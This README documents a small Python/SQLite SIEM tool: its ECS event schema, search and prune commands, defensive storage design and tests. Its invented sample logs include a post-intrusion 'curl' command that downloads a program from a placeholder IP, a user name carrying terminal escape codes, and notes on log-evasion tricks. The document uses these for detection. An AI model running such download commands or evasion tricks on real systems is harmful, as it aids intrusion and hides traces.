# minisiem

A small SIEM (*security information and event management*): one place for the events of many programs. An attack is
often in more than one log. Somebody tries passwords on one server, logs in, downloads a program, and this program asks
for a strange name in the DNS. In four logs with four formats, nobody sees that this is one story.

This is the first part: how an event looks, where it is stored, how to find it, and when it is deleted. The other parts
are in the [roadmap](../../ROADMAP.md): collectors, Sigma rules, alerts and a dashboard.

```console
$ python tests/samples.py events.jsonl
$ minisiem add events.jsonl --db siem.sqlite3
minisiem: 'events.jsonl': 8 events stored
minisiem: 'events.jsonl': line 9: unknown field 'source.adress'
minisiem: 'events.jsonl': lines that are NOT stored: 1
$ minisiem search failed --where source.ip=198.51.100.7 --db siem.sqlite3 | jq -c '[."@timestamp"[11:19], ."user.name"]'
["08:14:07","deploy"]
["08:14:05","deploy"]
["08:14:03","root"]
["08:14:01","admin"]
```

All events here are invented. What happened on this server after the last attempt?

```console
$ minisiem search --where host.name=web01.example.com --since 2026-12-30T08:14:09Z --db siem.sqlite3 | jq -c .
{"@timestamp":"2026-12-30T08:15:02.500000Z","event.module":"auditd","event.category":["process"],"event.type":["start"],"host.name":"web01.example.com","user.name":"deploy","process.command_line":"curl -o /tmp/x http://203.0.113.9/x","process.pid":5120,"event.ingested":"2026-12-30T14:03:48.143732Z"}
{"@timestamp":"2026-12-30T08:14:09.000000Z","event.module":"sshd","event.category":["authentication"],"event.outcome":"success","host.name":"web01.example.com","source.ip":"198.51.100.7","source.port":40109,"user.name":"deploy","message":"Accepted password for deploy from 198.51.100.7 port 40109 ssh2","event.ingested":"2026-12-30T14:03:48.143611Z"}
```

He guessed the password of `deploy`, and less than a minute later, `deploy` downloaded a program.

## Install

```bash
cd projects/09-minisiem
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"
```

Python 3.11 or newer. minisiem has no dependencies. SQLite comes with Python.

## Commands

| Command | What it does |
|---|---|
| `add FILE... --db DB` | Stores the events of a file, one JSON object in each line. Of each file, either all good lines are stored, or none |
| `search [WORD]... --db DB` | Prints the events that fit **all** conditions, the newest first |
| `prune --days N --db DB` | Deletes what arrived more than N days ago |

| Condition for `search` | Finds |
|---|---|
| `failed` | this word, anywhere in the event. `Failed` is the same |
| `'failed password'` | these words in this order |
| `'fail*'` | all words that begin like this |
| `--where source.ip=192.0.2.1` | events where this field has exactly this value |
| `--since 2026-12-30T08:00:00Z`, `--until ...` | a part of the time. A time always needs a zone (`Z` or `+05:00`) |

Exit codes: 0 everything is fine, 1 stored, but some lines are no events, 2 usage error, 3 it did not work.

A question with a mistake is an error, and not "no such event". That would sound as if nothing had happened:

```console
$ minisiem search --where source.adress=203.0.113.9 --db siem.sqlite3
minisiem: unknown field 'source.adress'
```

## How an event looks

One program writes `rhost`, another one `src_ip`, and the third one `client`. A rule would have to know all of them. So
every event gets the same names, and they are not mine: they are a part of the
[Elastic Common Schema](https://www.elastic.co/docs/reference/ecs) 9.5, which many tools know. `{"source": {"ip": "192.0.2.1"}}` and
`{"source.ip": "192.0.2.1"}` are the same. Only `@timestamp` is necessary.

| Fields | What they can have |
|---|---|
| `@timestamp` | when it happened. Always stored in UTC |
| `event.kind`, `event.category`\*, `event.type`\*, `event.outcome` | only the words that ECS allows, such as `authentication` or `failure` |
| `source.ip`, `destination.ip`, `host.ip`\* | an IP address |
| `source.port`, `destination.port`, `process.pid`, `event.severity`, `http.response.status_code` | a whole number |
| `source.mac`, `destination.mac` | a MAC address, stored as `00-00-5E-00-53-AF` |
| `host.name`, `observer.name`, `source.domain`, `destination.domain`, `dns.question.name`, `url.domain` | a name, stored in small letters and without the last dot |
| `file.hash.sha256` | a SHA-256 hash |
| `message`, `tags`\*, `event.action`, `event.code`, `event.original`, `event.module`, `event.dataset`, `log.level`, `log.file.path`, `ecs.version` | text |
| `user.name`, `user.domain`, `user.target.name`, `network.transport`, `network.protocol` | text |
| `process.name`, `process.executable`, `process.command_line`, `process.parent.name`, `process.parent.executable`, `process.parent.command_line` | text |
| `file.name`, `file.path`, `registry.path`, `dns.question.type`, `http.request.method`, `url.original`, `url.path`, `user_agent.original` | text |
| `rule.id`, `rule.name`, `threat.tactic.name`\*, `threat.technique.id`\*, `threat.technique.name`\* | text |
| `labels.` and a name of your own | text. For everything that has no other field |
| `event.ingested`, `minisiem.claimed_time`, `minisiem.cut`\* | only minisiem writes these |

\* a list. One value without a list is fine too.

**The same thing always has the same form.** A server with IPv6 writes `::ffff:198.51.100.7` for the client `198.51.100.7`. If
both were stored as they are, one attacker would have two names, and a rule would count only a part of his attempts. In
the example above, the line of 08:14:07 had the long form.

**A wrong name or type is an error, a strange text never is.** Names and types come from the program that sends the
event. If they are wrong, somebody must repair this program. But a user name comes from the attacker. If a text
could be a reason to refuse an event, he would choose a text that makes his own event disappear. So:

| In a text | What minisiem does |
|---|---|
| a zero byte, half of a surrogate pair, wrong UTF-8 | stores `U+FFFD` in this place |
| more than 32,768 characters | cuts it, and writes the name of the field into `minisiem.cut` |
| terminal codes, quotation marks, SQL | keeps it. The output is JSON in ASCII, so nothing can reach the terminal |

**Two values for one field are an error.** Of `{"user.name": "root", "user.name": "bob"}`, Python takes the last value, and
other programs take the first one. An attacker can use this to show two programs two different users.

## Two times

An event has the time when it happened (`@timestamp`) and the time when it arrived (`event.ingested`). The sender chooses the first
one, and he can lie. minisiem writes the second one.

```console
$ minisiem search 'nothing to see' --db siem.sqlite3
{"@timestamp": "2026-12-30T14:03:48.143985Z", "event.module": "web", "source.ip": "203.0.113.9", "user.name": "root\ufffd\u001b[2J", "message": "nothing to see here", "event.ingested": "2026-12-30T14:03:48.143985Z", "minisiem.claimed_time": "2099-01-01T00:00:00.000000Z"}
```

This event said that it is from the year 2099. It would be the first line of every search, for the next 72 years. Nothing can
happen after it arrives, so it gets the time of its arrival, and the false time is in its own field. Five
minutes are allowed, because clocks are never exactly the same.

`prune` looks only at the time of arrival. With the other one, an attacker could send events from 1970, and they
would be deleted the same night.

## The database

One table has the events as JSON, and nobody can change them: a trigger refuses it. A second one is an index of all words
([FTS5](https://www.sqlite.org/fts5.html), a part of SQLite). It works like the index at the end of a book: for each word, it knows
the events. So SQLite does not have to read all of them.

**Deleted must mean gone.** Logs have names and addresses of people, and they may not be kept for ever. But `DELETE` only
marks the place as free, and the bytes stay in the file. SQLite has an option that writes zeros over them
(`secure_delete`). I switched it on, and the deleted name was still there: the index of all words does not
remove a word, it only writes down that it is deleted. After `optimize`, it is gone. One test stores a name, deletes it, and
looks for its bytes in all files.

**A full database refuses new events.** The limit is `--max-mb`, normally 10,000. It could also delete the oldest ones to make
room. But then, an attacker could wash away his traces with a flood of harmless events.

**One place for names in the SQL.** Values are always behind a `?`, so they can never become a part of the command. But SQL
has no `?` for the name of a field. So every name must be in the list of fields before it goes into the SQL.
FTS5 has a small language too (`NOT`, `NEAR`, `user:`), so every search word is put between quotation marks.

I measured it with 1,000,000 generated events (351 MB of JSON), on a small server with two processors:

| | |
|---|---|
| `add` | 130 seconds, 23 MB of memory. The database has 681 MB |
| `search` for a rare word, or for an address, a user or a computer | 0.1 seconds |
| `search` for a field without an index, such as `source.port` | 0.9 seconds |
| `search` for a word that is in all events | 2 seconds |
| `prune` of 532,398 events | 28 seconds. Others can write in between, and search all the time |

## Limits

- It only reads events that already have these names. Collectors for syslog and other formats come next.
- An unknown field is an error, so events of other ECS programs may need a small change before `add`.
- `add` stores a file again if you use it twice.
- A false time in the past is stored as it is, because old logs are normal. `--since` does not find such an event.
  `--where`, words, and a look at `event.ingested` still do.
- A search finds whole words or their beginning. `asswor` does not find `password`. A word can also be cut in two by an
  invisible character (`pass`, U+200B, `word`), and then `password` does not find it. A phrase can begin in one field and end in the next
  one.
- What was cut off from a long text cannot be found. An attacker can write 32,768 spaces in front of his command. But then,
  `--where minisiem.cut=process.command_line` finds him.
- `prune` trusts the clock of this computer. If the clock is ten years ahead, it deletes everything.
- `prune` cannot delete copies: a backup, a snapshot, or old blocks of an SSD. The file does not get smaller either, but
  the space is used again.
- Who can write to the file can also delete events. Nothing is signed. Only the owner can read the database.
- It is made for one computer. SQLite in this mode (WAL) does not work on a network drive.

## Tests

```bash
../../scripts/check.sh 09-minisiem
```

The tests kill the program while it writes, fill the database, write from two sides at the same time, and look for deleted
names in the bytes of the files. One test compares 300 searches with a simple loop over all events. It found a real
mistake: words with an accent could not be found if they were in a list, because SQLite returned `caf\u00e9` for `café`.

I also broke the code in 766 small ways, to see if a test notices. 665 are noticed. In the first run, it was 640 of 773, and some of the
others were real gaps, for example a database that is only half created. What is left are mostly texts of messages, default values, and changes
that make no difference. And 116,000 events with random damage or hostile text did not crash it, and no event was refused because of a text.
I also compared all names, types and allowed words with the official list of ECS 9.5 (the package `@elastic/ecs`). The tests do not do this,
because they never use the network.
